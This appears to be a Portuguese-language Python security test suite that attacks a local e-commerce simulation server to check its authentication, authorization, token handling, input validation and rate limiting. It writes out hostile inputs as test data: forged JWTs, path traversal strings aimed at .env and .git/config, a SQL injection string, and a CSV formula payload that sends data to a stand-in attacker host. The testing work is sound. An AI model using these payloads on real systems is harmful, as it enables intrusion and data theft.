"""Ataques de segurança contra o servidor local da simulação.

Uso: python -m tests.simulacao.seguranca
Os testes de força bruta ficam por último e travam o IP local por alguns minutos
(o freio é em memória: reiniciar o servidor zera).
"""

from __future__ import annotations

import base64
import csv
import io
import hashlib
import hmac
import json
import os
import re
import statistics
import time
import uuid
from pathlib import Path

import jwt

from tests.simulacao.comum import (
    ADMIN,
    OUTRO,
    TESTE,
    Relatorio,
    Sessao,
    cadastrar,
    cliente,
    entrar,
    estoque_da_variante,
    ip_novo,
)

rel = Relatorio("seguranca")
RAIZ_PROJETO = Path(__file__).resolve().parents[2]
SKU_UNICO = "PRA-AVA-CAR-162-CAR"  # variante com uma peça no seed


def sem_login() -> None:
    http = cliente()
    privadas = [
        ("GET", "/api/auth/me"),
        ("GET", "/api/auth/me/orders"),
        ("GET", "/api/me/addresses"),
        ("GET", "/api/me/favorites"),
        ("GET", "/api/me/clube"),
        ("GET", "/api/cep/01310100"),
        ("POST", "/api/checkout"),
        ("GET", "/api/orders/DRP-0000-000000"),
        ("GET", "/api/admin/orders"),
        ("GET", "/api/painel/resumo"),
        ("GET", "/api/painel/clientes"),
        ("GET", "/api/painel/relatorios/clientes.csv"),
    ]
    abertas = [
        f"{m} {u}={r.status_code}"
        for m, u in privadas
        if (r := http.request(m, u, json={})).status_code not in (401, 403)
    ]
    rel.registrar(
        "S01",
        f"{len(privadas)} rotas privadas recusam quem não fez login",
        "FALHA" if abertas else "OK",
        ", ".join(abertas),
    )


def papel(cliente_comum: Sessao) -> None:
    rotas = [
        ("GET", "/api/admin/orders"),
        ("GET", "/api/painel/resumo"),
        ("GET", "/api/painel/vendas"),
        ("GET", "/api/painel/clientes"),
        ("GET", "/api/painel/estoque"),
        ("GET", "/api/painel/relatorios/clientes.csv"),
        ("PUT", "/api/painel/produtos/prancha-avalanche-carbon"),
        ("POST", f"/api/painel/variantes/{SKU_UNICO}/movimento"),
        ("PUT", f"/api/painel/variantes/{SKU_UNICO}/minimo"),
    ]
    furos = []
    for m, u in rotas:
        r = cliente_comum.http.request(
            m,
            u,
            headers=cliente_comum.h,
            json={"preco": "1.00", "tipo": "inbound", "quantidade": 999, "minimo": 0},
        )
        if r.status_code != 403:
            furos.append(f"{m} {u}={r.status_code}")
    rel.registrar(
        "S02",
        f"Cliente comum não acessa nenhuma das {len(rotas)} rotas do painel/admin",
        "FALHA" if furos else "OK",
        ", ".join(furos),
    )


def isolamento(a: Sessao, b: Sessao) -> None:
    end = a.post(
        "/api/me/addresses",
        json={
            "rotulo": "Casa",
            "destinatario": "Fulano",
            "cep": "01310-100",
            "logradouro": "Av. Paulista",
            "numero": "1",
            "complemento": "",
            "bairro": "Bela Vista",
            "cidade": "São Paulo",
            "uf": "SP",
        },
    )
    produtos = a.http.get("/api/products").json()
    sku = next(
        v["sku"]
        for p in produtos
        for v in a.http.get(f"/api/products/{p['slug']}").json()["variants"]
        if v["available"] >= 5
    )
    pedido = a.checkout([(sku, 1)])
    numero = pedido.json()["number"]
    a.post(f"/api/orders/{numero}/payments", json={"metodo": "pix"})
    eid = end.json()["id"]
    tentativas = {
        "GET pedido": b.get(f"/api/orders/{numero}").status_code,
        "rastreio": b.get(f"/api/orders/{numero}/tracking").status_code,
        "pagar": b.post(f"/api/orders/{numero}/payments", json={"metodo": "pix"}).status_code,
        "simular pago": b.post(f"/api/orders/{numero}/simulate").status_code,
        "editar endereço": b.http.put(
            f"/api/me/addresses/{eid}", headers=b.h, json=end.json()
        ).status_code,
        "apagar endereço": b.http.delete(f"/api/me/addresses/{eid}", headers=b.h).status_code,
        "reusar Idempotency-Key": b.checkout(
            [(sku, 1)], chave=pedido.request.headers["Idempotency-Key"]
        ).status_code,
    }
    vazou = {k: v for k, v in tentativas.items() if v < 400}
    rel.registrar(
        "S03",
        "Um cliente não lê, paga, simula nem apaga pedido/endereço de outro (IDOR)",
        "FALHA" if vazou else "OK",
        json.dumps(tentativas),
    )


def _b64(dados: bytes) -> str:
    return base64.urlsafe_b64encode(dados).rstrip(b"=").decode()


def _assinar_hs256(corpo: dict, chave: bytes) -> str:
    """JWT HS256 montado na mão (o PyJWT recusa chave vazia)."""
    inicio = f"{_b64(b'{"alg":"HS256","typ":"JWT"}')}.{_b64(json.dumps(corpo).encode())}"
    return f"{inicio}.{_b64(hmac.new(chave, inicio.encode(), hashlib.sha256).digest())}"


def tokens(a: Sessao) -> None:
    corpo = jwt.decode(a.token, options={"verify_signature": False})
    corpo_admin = {**corpo, "role": "admin"}
    cab_none = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b"=").decode()
    pay = base64.urlsafe_b64encode(json.dumps(corpo_admin).encode()).rstrip(b"=").decode()
    forjados = {
        "alg none": f"{cab_none}.{pay}.",
        "segredo de dev público": jwt.encode(
            corpo_admin, "drop-dev-secret-nao-use-fora-da-sua-maquina", "HS256"
        ),
        "segredo vazio": _assinar_hs256(corpo_admin, b""),
        "papel trocado sem reassinar": ".".join(
            [a.token.split(".")[0], pay, a.token.split(".")[2]]
        ),
        "lixo": "abc.def.ghi",
        "gigante": "a" * 20000,
    }
    http = cliente()
    entraram = [
        n
        for n, t in forjados.items()
        if http.get("/api/painel/resumo", headers={"Authorization": f"Bearer {t}"}).status_code
        == 200
    ]
    rel.registrar(
        "S04",
        f"Tokens forjados ({len(forjados)} variações) não abrem o painel",
        "FALHA" if entraram else "OK",
        ", ".join(entraram),
    )


def refresh_e_logout() -> None:
    http = cliente()
    r = http.post("/api/auth/login", json={"email": OUTRO[0], "senha": OUTRO[1]})
    cookie = r.headers.get("set-cookie", "")
    faltas = [
        f
        for f in ("HttpOnly", "SameSite=Strict", "Path=/api/auth")
        if f.lower() not in cookie.lower()
    ]
    rel.registrar(
        "S05",
        "Cookie do refresh com HttpOnly, SameSite=Strict e Path=/api/auth",
        "FALHA" if faltas else "OK",
        ", ".join(faltas),
    )

    antigo = http.cookies.get("drop_refresh")
    r1 = http.post("/api/auth/refresh")
    # Dentro de 10 s o token recém-trocado ainda vale (várias abas abertas juntas).
    # Fora dessa janela, reuso é roubo: derruba a sessão inteira.
    time.sleep(11)
    reuso = cliente().post("/api/auth/refresh", cookies={"drop_refresh": antigo})
    novo_apos_reuso = http.post("/api/auth/refresh")
    rel.registrar(
        "S06",
        "Reuso de refresh antigo (fora da janela de 10 s) é recusado e derruba a sessão inteira",
        "OK"
        if r1.status_code == 200 and reuso.status_code == 401 and novo_apos_reuso.status_code == 401
        else "FALHA",
        f"{r1.status_code}/{reuso.status_code}/{novo_apos_reuso.status_code}",
    )

    http2 = cliente()
    http2.post("/api/auth/login", json={"email": OUTRO[0], "senha": OUTRO[1]})
    guardado = http2.cookies.get("drop_refresh")
    http2.post("/api/auth/logout")
    depois = cliente().post("/api/auth/refresh", cookies={"drop_refresh": guardado})
    rel.registrar(
        "S07",
        "Logout revoga o refresh no servidor",
        "OK" if depois.status_code == 401 else "FALHA",
        f"refresh após logout: {depois.status_code}",
    )


def webhook(a: Sessao) -> None:
    http = cliente()
    evento = {"event_id": f"ev-{uuid.uuid4().hex}", "provider_id": "x", "status": "approved"}
    sem = http.post("/api/webhooks/payments", json=evento).status_code
    errado = http.post(
        "/api/webhooks/payments", json=evento, headers={"X-Webhook-Secret": "chute"}
    ).status_code
    rel.registrar(
        "S08",
        "Webhook de pagamento sem segredo ou com segredo errado é recusado",
        "OK" if sem == 401 and errado == 401 else "FALHA",
        f"sem: {sem}, errado: {errado}",
    )


def preco_e_quantidade(a: Sessao, admin: Sessao) -> None:
    produto = a.http.get("/api/products/garrafa-termo-artico").json()
    v = next(v for v in produto["variants"] if v["available"] >= 3)
    r = a.checkout([(v["sku"], 1)], preco="0.01", total="0.01", subtotal="0.01", frete="0")
    total = float(r.json()["total"])
    rel.registrar(
        "S09",
        "Preço e total enviados pelo navegador são ignorados",
        "OK" if total >= float(v["price"]) else "FALHA",
        f"preço {v['price']}, total cobrado {total}",
    )

    invalidas = [a.checkout([(v["sku"], q)]).status_code for q in (0, -1, 21, 10**12)]
    rel.registrar(
        "S10",
        "Quantidade zero, negativa ou absurda é recusada",
        "OK" if all(s == 422 for s in invalidas) else "FALHA",
        f"status {invalidas}",
    )

    antes = estoque_da_variante(SKU_UNICO, admin)["disponivel"]
    r = a.checkout([(SKU_UNICO, 1), (SKU_UNICO, 1), (SKU_UNICO, 1)])
    depois = estoque_da_variante(SKU_UNICO, admin)
    rel.registrar(
        "S11",
        "Mesmo SKU repetido em várias linhas não reserva além do estoque",
        "FALHA" if r.status_code in (200, 201) and antes < 3 else "OK",
        f"saldo antes {antes}, resposta {r.status_code}, "
        f"disponível depois {depois['disponivel']}, reservado {depois['reservado']}",
    )
    if r.status_code in (200, 201):  # devolve a peça para os próximos testes
        a.post(f"/api/orders/{r.json()['number']}/payments", json={"metodo": "pix"})
        a.post(f"/api/orders/{r.json()['number']}/simulate", params={"desfecho": "expired"})


def segredos() -> None:
    valores = {
        k: os.environ.get(k, "")
        for k in ("JWT_SECRET", "WEBHOOK_SECRET", "ADMIN_SENHA", "RESEND_API_KEY")
    }
    for linha in (RAIZ_PROJETO / ".env").read_text(encoding="utf-8").splitlines():
        m = re.match(
            r"\s*(JWT_SECRET|WEBHOOK_SECRET|ADMIN_SENHA|RESEND_API_KEY)\s*=\s*\"?([^\"]*)\"?", linha
        )
        if m and m.group(2):
            valores[f"{m.group(1)} (.env real)"] = m.group(2)
    valores = {k: v for k, v in valores.items() if len(v) >= 8}
    achados = []
    http = cliente()
    arquivos = [
        p
        for p in (RAIZ_PROJETO / "web").rglob("*")
        if p.suffix in (".js", ".html", ".css", ".json", ".txt")
    ]
    for arq in arquivos:
        url = "/" + arq.relative_to(RAIZ_PROJETO / "web").as_posix()
        texto = http.get(url).text
        for nome, valor in valores.items():
            if valor in texto:
                achados.append(f"{nome} em {url}")
        for termo in (
            "password_hash",
            "JWT_SECRET",
            "WEBHOOK_SECRET",
            "ADMIN_SENHA",
            "RESEND_API_KEY",
        ):
            if termo in texto:
                achados.append(f'"{termo}" em {url}')
    cfg = http.get("/api/config").text
    if any(v in cfg for v in valores.values()):
        achados.append("/api/config")
    rel.registrar(
        "S12",
        f"Chaves e segredos fora do que o navegador baixa ({len(arquivos)} arquivos + /api/config)",
        "FALHA" if achados else "OK",
        " | ".join(achados[:5]),
    )

    caminhos = [
        "/.env",
        "/.env.example",
        "/drop.db",
        "/sim.db",
        "/app/config.py",
        "/../.env",
        "/..%2f.env",
        "/%2e%2e/.env",
        "/static/../../.env",
        "/static/%2e%2e/%2e%2e/.env",
        "/outbox/",
        "/logs/rodar.log",
        "/alembic.ini",
        "/.git/config",
        "/requirements.txt",
        "/drop-deploy.zip",
    ]
    expostos = []
    for c in caminhos:
        r = http.get(c)
        if r.status_code == 200 and re.search(
            r"JWT_SECRET|SQLite format|\[core\]|sqlalchemy|Flask==|PK\x03\x04|from app", r.text
        ):
            expostos.append(c)
    rel.registrar(
        "S13",
        f"Arquivos sensíveis inacessíveis ({len(caminhos)} caminhos, inclusive path traversal)",
        "FALHA" if expostos else "OK",
        ", ".join(expostos),
    )

    usuarios = cliente().get("/api/painel/clientes")  # sem login
    rel.registrar(
        "S14",
        "Hash de senha nunca aparece em resposta da API",
        "OK" if "argon2" not in usuarios.text else "FALHA",
    )


def cabecalhos() -> None:
    http = cliente()
    faltas = []
    for url in ("/", "/painel/", "/api/products"):
        h = http.get(url).headers
        for nome, contem in (
            ("content-security-policy", ""),
            ("x-content-type-options", "nosniff"),
            ("x-frame-options", ""),
            ("referrer-policy", ""),
        ):
            v = h.get(nome)
            if v is None or contem not in v.lower():
                faltas.append(f"{url}:{nome}")
    rel.registrar(
        "S15",
        "Cabeçalhos de segurança (CSP, nosniff, X-Frame-Options, Referrer-Policy)",
        "FALHA" if faltas else "OK",
        ", ".join(sorted(set(faltas)))[:300],
    )

    cors = http.get("/api/auth/me", headers={"Origin": "https://atacante.example"})
    rel.registrar(
        "S16",
        "CORS não libera origem estranha",
        "FALHA" if cors.headers.get("access-control-allow-origin") else "OK",
    )

    r = http.get("/api/rota-que-nao-existe")
    rel.registrar(
        "S17",
        "Erros não vazam traceback nem caminho de arquivo",
        "FALHA" if re.search(r"Traceback|File \"|\\\\Users\\\\|site-packages", r.text) else "OK",
    )


def entradas_malformadas(a: Sessao, admin: Sessao) -> None:
    lixo = [
        None,
        "texto",
        12,
        [],
        {"__proto__": {"admin": True}},
        {"email": "a" * 100000},
        {"nome": "x" * 300000, "senha": "y" * 300000},
        {"itens": [{"sku": "x", "quantidade": 1}] * 5000},
        {"cep": "'; DROP TABLE users;--"},
        {"quantidade": 10**40, "tipo": "inbound"},
        {"quantidade": -(10**40), "tipo": "adjustment", "motivo": "x"},
        {"preco": "-1"},
        {"preco": "1e400"},
        {"minimo": 10**30},
    ]
    rotas = [
        ("POST", "/api/auth/register", None),
        ("POST", "/api/auth/login", None),
        ("POST", "/api/checkout", a),
        ("POST", "/api/me/addresses", a),
        ("POST", "/api/me/favorites", a),
        ("PUT", "/api/painel/produtos/garrafa-termo-artico", admin),
        ("POST", f"/api/painel/variantes/{SKU_UNICO}/movimento", admin),
        ("PUT", f"/api/painel/variantes/{SKU_UNICO}/minimo", admin),
    ]
    quebras = []
    total = 0
    for m, u, s in rotas:
        for corpo in lixo:
            total += 1
            cab = {**(s.h if s else {}), "Idempotency-Key": uuid.uuid4().hex}
            r = (s.http if s else cliente()).request(m, u, headers=cab, json=corpo)
            if r.status_code >= 500:
                quebras.append(f"{m} {u} {str(corpo)[:40]} -> {r.status_code}")
    for u in (
        "/api/products?preco_max=abc&ordem=;--",
        "/api/cep/../../etc",
        "/api/painel/vendas?de=2026-99-99",
        "/api/painel/serie?faixa=xyz",
        "/api/painel/clientes/%00",
        "/api/orders/" + "A" * 5000,
    ):
        total += 1
        r = admin.get(u)
        if r.status_code >= 500:
            quebras.append(f"GET {u[:50]} -> {r.status_code}")
    rel.registrar(
        "S18",
        f"Entradas malformadas e de injeção ({total} chamadas) não derrubam o servidor (sem 500)",
        "FALHA" if quebras else "OK",
        " | ".join(quebras[:6]),
    )

    inicio = time.perf_counter()
    r = cliente().post(
        "/api/auth/login",
        content=b'{"email":"' + b"a" * 30_000_000 + b'"}',
        headers={"Content-Type": "application/json"},
    )
    seg = time.perf_counter() - inicio
    rel.registrar(
        "S19",
        "Requisição gigante (30 MB) é recusada logo (limite de tamanho)",
        "OK" if r.status_code == 413 else "AVISO",
        f"status {r.status_code} em {seg:.1f}s"
        + ("" if r.status_code == 413 else "; sem limite o servidor lê tudo na memória"),
    )


def csv_formula(admin: Sessao) -> None:
    carga = '=HYPERLINK("https://atacante.example/?d="&A2;"Clique")'
    s = cadastrar(nome=carga)
    produto = s.http.get("/api/products/garrafa-termo-artico").json()
    v = next(v for v in produto["variants"] if v["available"] >= 2)
    s.checkout([(v["sku"], 1)], nome=carga)
    texto = (
        admin.get("/api/painel/relatorios/clientes.csv").text
        + admin.get("/api/painel/relatorios/vendas.csv").text
    )
    celulas = [
        c for linha in csv.reader(io.StringIO(texto.replace("﻿", "")), delimiter=";") for c in linha
    ]
    cru = any(c.startswith(("=", "+", "-", "@")) and "HYPERLINK" in c for c in celulas)
    rel.registrar(
        "S20",
        "Exportação CSV neutraliza fórmulas digitadas por clientes (injeção de CSV)",
        "FALHA" if cru else "OK",
        "nome '=HYPERLINK(...)' sai como fórmula no Excel do admin" if cru else "",
    )


def estoque_preso() -> None:
    """Uma conta tenta abrir vários pedidos e nunca pagar (OWASP OAT-021)."""
    s = cadastrar()
    produtos = s.http.get("/api/products").json()
    skus = [
        v["sku"]
        for p in produtos[:8]
        for v in s.http.get(f"/api/products/{p['slug']}").json()["variants"]
        if v["available"] > 1
    ][:8]
    codigos = [s.checkout([(sku, 1)]).status_code for sku in skus]
    abertos = codigos.count(201)
    rel.registrar(
        "S21",
        "Uma conta não segura estoque com pedidos sem pagar além do limite",
        "OK" if abertos <= 3 else "AVISO",
        f"{abertos} pedidos pendentes aceitos de {len(codigos)} tentativas ({codigos})",
    )
    # Teste de cartões roubados (OAT-001): recusas seguidas no mesmo pedido.
    numero = next(
        (
            s.get(f"/api/orders/{o['number']}").json()["number"]
            for o in s.get("/api/auth/me/orders").json()
            if o["status"] == "pending"
        ),
        None,
    )
    if numero:
        tentativas = [
            s.post(
                f"/api/orders/{numero}/payments",
                json={"metodo": "card", "card_token": "tok_recusado"},
            ).status_code
            for _ in range(6)
        ]
        rel.registrar(
            "S27",
            "Cartões recusados em sequência (teste de cartão roubado) são barrados",
            "OK" if 429 in tentativas else "FALHA",
            f"{tentativas}",
        )


def forca_bruta() -> None:
    http = cliente(ip_novo())
    alvo = f"vitima-{uuid.uuid4().hex[:6]}@exemplo.com"
    codigos = [
        http.post("/api/auth/login", json={"email": alvo, "senha": f"x{i}"}).status_code
        for i in range(7)
    ]
    rel.registrar(
        "S22",
        "Força bruta numa conta é freada (429)",
        "OK" if 429 in codigos else "FALHA",
        f"{codigos}",
    )

    cabecalho = [
        http.post(
            "/api/auth/login",
            json={"email": alvo, "senha": "y"},
            headers={"X-Forwarded-For": f"10.0.0.{i}"},
        ).status_code
        for i in range(5)
    ]
    rel.registrar(
        "S23",
        "Trocar X-Forwarded-For não solta o freio",
        "OK" if all(c == 429 for c in cabecalho) else "FALHA",
        f"{cabecalho}",
    )


def pulverizacao() -> None:
    """Uma senha contra muitas contas, intercalando logins certos na própria conta."""
    ip = ip_novo()
    http = cliente(ip)
    propria = cadastrar(ip=ip)
    barrados = 0
    for i in range(24):
        r = http.post(
            "/api/auth/login",
            json={"email": f"alvo{i}-{uuid.uuid4().hex[:4]}@exemplo.com", "senha": "Verao2026!"},
        )
        barrados += r.status_code == 429
        if i % 4 == 3:
            http.post(
                "/api/auth/login", json={"email": propria.email, "senha": "Senha-Forte-2026!"}
            )
    rel.registrar(
        "S24",
        "Pulverização de senha (1 senha x 24 contas) do mesmo IP é freada, "
        "mesmo intercalando login certo",
        "OK" if barrados else "FALHA",
        f"{barrados} de 24 barradas"
        + ("" if barrados else ": o login certo zera também o contador do IP"),
    )


def bloqueio_por_terceiro() -> None:
    s = cadastrar()
    ip = ip_novo()
    http = cliente(ip)
    for i in range(5):
        http.post("/api/auth/login", json={"email": s.email, "senha": f"chute{i}"})
    dono = cliente(ip).post(
        "/api/auth/login", json={"email": s.email, "senha": "Senha-Forte-2026!"}
    )
    rel.registrar(
        "S25",
        "Terceiro que erra a senha de alguém 5 vezes bloqueia o dono (negação de serviço)",
        "OK" if dono.status_code == 200 else "AVISO",
        f"dono recebeu {dono.status_code} por 5 min" if dono.status_code != 200 else "",
    )


def enumeracao() -> None:
    tempos = {"existe": [], "nao": []}
    for i in range(4):  # 5 erros na mesma conta ja travam o e-mail
        http = cliente(ip_novo())
        t = time.perf_counter()
        http.post("/api/auth/login", json={"email": "teste@drop.com", "senha": f"errada{i}x"})
        tempos["existe"].append(time.perf_counter() - t)
        t = time.perf_counter()
        http.post("/api/auth/login", json={"email": f"ninguem{i}@exemplo.com", "senha": "errada"})
        tempos["nao"].append(time.perf_counter() - t)
    a, b = statistics.median(tempos["existe"]) * 1000, statistics.median(tempos["nao"]) * 1000
    rel.registrar(
        "S26",
        "Tempo do login não revela se o e-mail existe",
        "OK" if abs(a - b) < 60 else "AVISO",
        f"{a:.0f} ms x {b:.0f} ms",
    )


def main() -> int:
    admin = entrar(*ADMIN)
    a = entrar(*TESTE)
    b = entrar(*OUTRO)
    if not (admin and a and b):
        raise SystemExit("login inicial falhou: confira o servidor e o banco da simulação")
    sem_login()
    papel(a)
    isolamento(a, b)
    tokens(a)
    refresh_e_logout()
    webhook(a)
    preco_e_quantidade(a, admin)
    segredos()
    cabecalhos()
    entradas_malformadas(a, admin)
    csv_formula(admin)
    estoque_preso()
    # Por último: travam o IP local no freio de login.
    enumeracao()
    forca_bruta()
    pulverizacao()
    bloqueio_por_terceiro()
    return rel.fechar()


if __name__ == "__main__":
    raise SystemExit(main())
